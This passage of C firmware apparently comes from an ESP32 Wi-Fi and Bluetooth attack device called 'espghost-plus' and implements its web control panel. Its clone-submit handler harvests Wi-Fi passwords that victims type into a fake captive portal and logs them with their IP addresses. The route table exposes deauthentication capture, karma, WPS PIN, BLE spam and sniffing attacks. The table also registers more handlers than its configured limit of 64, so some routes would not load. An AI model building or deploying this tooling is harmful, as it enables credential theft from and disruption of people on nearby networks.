    int r = httpd_req_recv(req, buf, total);
    if (r <= 0) return httpd_resp_send_err(req,400,"no body");
    buf[r] = 0;
    char pass[128] = {0};
    /* try urlencoded body: pass=... */
    char *p = strstr(buf, "pass=");
    if (p) {
        p += 5;
        char tmp[128] = {0};
        size_t i=0; while(p[i] && p[i] != '&' && i+1 < sizeof(tmp)) { tmp[i]=p[i]; i++; }
        tmp[i]=0;
        url_decode(pass, tmp, sizeof(pass));
    } else {
        url_decode(pass, buf, sizeof(pass));
    }
    char ipstr[20] = "-";
    int fd = httpd_req_to_sockfd(req);
    struct sockaddr_in addr; socklen_t alen = sizeof(addr);
    if (fd >= 0 && getpeername(fd, (struct sockaddr*)&addr, &alen) == 0) {
        inet_ntoa_r(addr.sin_addr, ipstr, sizeof(ipstr));
    }
    clone_ap_record_submit(ipstr, pass);
    httpd_resp_set_type(req, "application/json");
    return httpd_resp_sendstr(req, "{\"ok\":true}");
}

static esp_err_t log_get(httpd_req_t *req){
    char *buf = calloc(1, 4096);
    if (!buf) return httpd_resp_send_err(req,500,"oom");
    app_log_read(buf, 4096);
    httpd_resp_set_type(req, "text/plain");
    httpd_resp_sendstr(req, buf);
    free(buf);
    return ESP_OK;
}

static esp_err_t storage_get(httpd_req_t *req){
    size_t total=0,used=0; storage_info(&total,&used);
    cJSON *o=cJSON_CreateObject();
    cJSON_AddNumberToObject(o,"total",total); cJSON_AddNumberToObject(o,"used",used); cJSON_AddNumberToObject(o,"free", total>used?total-used:0);
    char *out=cJSON_PrintUnformatted(o); httpd_resp_set_type(req,"application/json"); httpd_resp_sendstr(req,out); free(out); cJSON_Delete(o); return ESP_OK;
}

static esp_err_t storage_clear_post(httpd_req_t *req){
    app_log("web: clear pcaps requested");
    // stop active capture/sniff to release file handles
    sniffer_stop();
    capture_stop();
    storage_clear_pcaps();
    return httpd_resp_sendstr(req,"ok");
}

static esp_err_t files_get(httpd_req_t *req){
    cJSON *o=cJSON_CreateObject(); cJSON *arr=cJSON_CreateArray();
    DIR *d = opendir(CAPTURE_DIR);
    if (d) {
        struct dirent *e;
        while ((e = readdir(d)) != NULL) {
            if (e->d_name[0] == '.') continue;
            cJSON_AddItemToArray(arr, cJSON_CreateString(e->d_name));
        }
        closedir(d);
    } else {
        app_state_t *s=app_state_get();
        if(strlen(s->pcap_file)) cJSON_AddItemToArray(arr,cJSON_CreateString(s->pcap_file+strlen(CAPTURE_DIR)+1));
    }
    cJSON_AddItemToObject(o,"files",arr);
    char *out=cJSON_PrintUnformatted(o); httpd_resp_set_type(req,"application/json"); httpd_resp_sendstr(req,out); free(out); cJSON_Delete(o); return ESP_OK;
}

static esp_err_t download_get(httpd_req_t *req){
    char name[64]=""; if(!qget(req,"name",name,sizeof(name))) return httpd_resp_send_err(req,400,"name required");
    if(strstr(name,"..")||strchr(name,'/')) return httpd_resp_send_err(req,400,"bad name");
    char path[128]; snprintf(path,sizeof(path), CAPTURE_DIR "/%s", name);
    FILE *f=fopen(path,"rb"); if(!f) return httpd_resp_send_err(req,404,"not found");
    httpd_resp_set_type(req,"application/vnd.tcpdump.pcap");
    char buf[1024]; size_t n; while((n=fread(buf,1,sizeof(buf),f))>0){ if(httpd_resp_send_chunk(req,buf,n)!=ESP_OK){ fclose(f); httpd_resp_sendstr_chunk(req,NULL); return ESP_FAIL; } }
    fclose(f); return httpd_resp_send_chunk(req,NULL,0);
}

static httpd_uri_t routes[] = {
    { .uri="/", .method=HTTP_GET, .handler=root_get },
    { .uri="/api/status", .method=HTTP_GET, .handler=status_get },
    { .uri="/api/scan", .method=HTTP_POST, .handler=scan_post },
    { .uri="/api/scan", .method=HTTP_GET, .handler=scan_post },
    { .uri="/api/scan_stop", .method=HTTP_POST, .handler=scan_stop_post },
    { .uri="/api/scan_stop", .method=HTTP_GET, .handler=scan_stop_post },
    { .uri="/api/scan_results", .method=HTTP_GET, .handler=scan_results_get },
    { .uri="/api/select", .method=HTTP_POST, .handler=select_post },
    { .uri="/api/select", .method=HTTP_GET, .handler=select_post },
    { .uri="/api/recon_clear", .method=HTTP_POST, .handler=recon_clear_post },
    { .uri="/api/recon_clear", .method=HTTP_GET, .handler=recon_clear_post },
    { .uri="/api/wps_pins", .method=HTTP_GET, .handler=wps_pins_get },
    { .uri="/api/sniff", .method=HTTP_POST, .handler=sniff_post },
    { .uri="/api/sniff", .method=HTTP_GET, .handler=sniff_post },
    { .uri="/api/sniff_stop", .method=HTTP_POST, .handler=sniff_stop_post },
    { .uri="/api/capture", .method=HTTP_POST, .handler=capture_post },
    { .uri="/api/capture", .method=HTTP_GET, .handler=capture_post },
    { .uri="/api/capture_smart", .method=HTTP_POST, .handler=capture_smart_post },
    { .uri="/api/capture_smart", .method=HTTP_GET, .handler=capture_smart_post },
    { .uri="/api/capture_deauth", .method=HTTP_POST, .handler=capture_deauth_post },
    { .uri="/api/capture_deauth", .method=HTTP_GET, .handler=capture_deauth_post },
    { .uri="/api/capture_stop", .method=HTTP_POST, .handler=capture_stop_post },
    { .uri="/api/capture_stop", .method=HTTP_GET, .handler=capture_stop_post },
    { .uri="/api/active", .method=HTTP_POST, .handler=active_post },
    { .uri="/api/active", .method=HTTP_GET, .handler=active_post },
    { .uri="/api/active_stop", .method=HTTP_POST, .handler=active_stop_post },
    { .uri="/api/active_stop", .method=HTTP_GET, .handler=active_stop_post },
    { .uri="/api/karma_start", .method=HTTP_POST, .handler=karma_start_post },
    { .uri="/api/karma_start", .method=HTTP_GET, .handler=karma_start_post },
    { .uri="/api/karma_stop", .method=HTTP_POST, .handler=karma_stop_post },
    { .uri="/api/karma_stop", .method=HTTP_GET, .handler=karma_stop_post },
    { .uri="/api/karma_status", .method=HTTP_GET, .handler=karma_status_get },
    { .uri="/api/ble_scan", .method=HTTP_POST, .handler=ble_scan_post },
    { .uri="/api/ble_scan", .method=HTTP_GET, .handler=ble_scan_post },
    { .uri="/api/ble_scan_stop", .method=HTTP_POST, .handler=ble_scan_stop_post },
    { .uri="/api/ble_scan_stop", .method=HTTP_GET, .handler=ble_scan_stop_post },
    { .uri="/api/ble_clear", .method=HTTP_POST, .handler=ble_clear_post },
    { .uri="/api/ble_clear", .method=HTTP_GET, .handler=ble_clear_post },
    { .uri="/api/ble_results", .method=HTTP_GET, .handler=ble_results_get },
    { .uri="/api/ble_export", .method=HTTP_GET, .handler=ble_export_get },
    { .uri="/api/ble_gatt", .method=HTTP_POST, .handler=ble_gatt_post },
    { .uri="/api/ble_gatt", .method=HTTP_GET, .handler=ble_gatt_post },
    { .uri="/api/ble_gatt_status", .method=HTTP_GET, .handler=ble_gatt_status_get },
    { .uri="/api/ble_gatt_disconnect", .method=HTTP_POST, .handler=ble_gatt_disconnect_post },
    { .uri="/api/ble_gatt_disconnect", .method=HTTP_GET, .handler=ble_gatt_disconnect_post },
    { .uri="/api/ble_spam", .method=HTTP_POST, .handler=ble_spam_post },
    { .uri="/api/ble_spam", .method=HTTP_GET, .handler=ble_spam_post },
    { .uri="/api/ble_spam_stop", .method=HTTP_POST, .handler=ble_spam_stop_post },
    { .uri="/api/ble_spam_stop", .method=HTTP_GET, .handler=ble_spam_stop_post },
    { .uri="/api/ble_spam_status", .method=HTTP_GET, .handler=ble_spam_status_get },
    { .uri="/api/clone_start", .method=HTTP_POST, .handler=clone_start_post },
    { .uri="/api/clone_start", .method=HTTP_GET, .handler=clone_start_post },
    { .uri="/api/clone_stop", .method=HTTP_POST, .handler=clone_stop_post },
    { .uri="/api/clone_stop", .method=HTTP_GET, .handler=clone_stop_post },
    { .uri="/api/clone_status", .method=HTTP_GET, .handler=clone_status_get },
    { .uri="/api/clone_submit", .method=HTTP_POST, .handler=clone_submit_post },
    { .uri="/admin", .method=HTTP_GET, .handler=admin_get },
    { .uri="/portal", .method=HTTP_GET, .handler=portal_get },
    { .uri="/generate_204", .method=HTTP_GET, .handler=captive_redirect },
    { .uri="/hotspot-detect.html", .method=HTTP_GET, .handler=captive_redirect },
    { .uri="/connecttest.txt", .method=HTTP_GET, .handler=captive_redirect },
    { .uri="/redirect", .method=HTTP_GET, .handler=captive_redirect },
    { .uri="/ncsi.txt", .method=HTTP_GET, .handler=captive_redirect },
    { .uri="/api/log", .method=HTTP_GET, .handler=log_get },
    { .uri="/api/storage", .method=HTTP_GET, .handler=storage_get },
    { .uri="/api/storage/clear", .method=HTTP_POST, .handler=storage_clear_post },
    { .uri="/api/storage/clear", .method=HTTP_GET, .handler=storage_clear_post },
    { .uri="/api/files", .method=HTTP_GET, .handler=files_get },
    { .uri="/api/download", .method=HTTP_GET, .handler=download_get },
};

static bool uri_match(const char *ref, const char *uri, size_t len) {
    (void)len;
    size_t ref_len = strlen(ref);
    size_t path_len = strcspn(uri, "?");
    if (path_len == ref_len && strncmp(ref, uri, ref_len) == 0) return true;
    if (ref_len > 0 && ref[ref_len - 1] == '*') {
        return (path_len >= ref_len - 1) && (strncmp(ref, uri, ref_len - 1) == 0);
    }
    return false;
}

esp_err_t web_ui_start(void)
{
    httpd_config_t cfg = HTTPD_DEFAULT_CONFIG();
    cfg.uri_match_fn = uri_match;
    cfg.stack_size = 8192;
    cfg.max_uri_handlers = 64;
    cfg.lru_purge_enable = true;
    ESP_ERROR_CHECK(httpd_start(&s_server, &cfg));
    for (size_t i=0;i<sizeof(routes)/sizeof(routes[0]);i++) httpd_register_uri_handler(s_server, &routes[i]);
    httpd_register_err_handler(s_server, HTTPD_404_NOT_FOUND, not_found_handler);
    app_log("web ui ready %s http://192.168.4.1/ (AP ssid=espghost-plus)", APP_VERSION);
    ESP_LOGI(TAG, "web ui on http://192.168.4.1/ (AP: espghost-plus)");
    return ESP_OK;
}
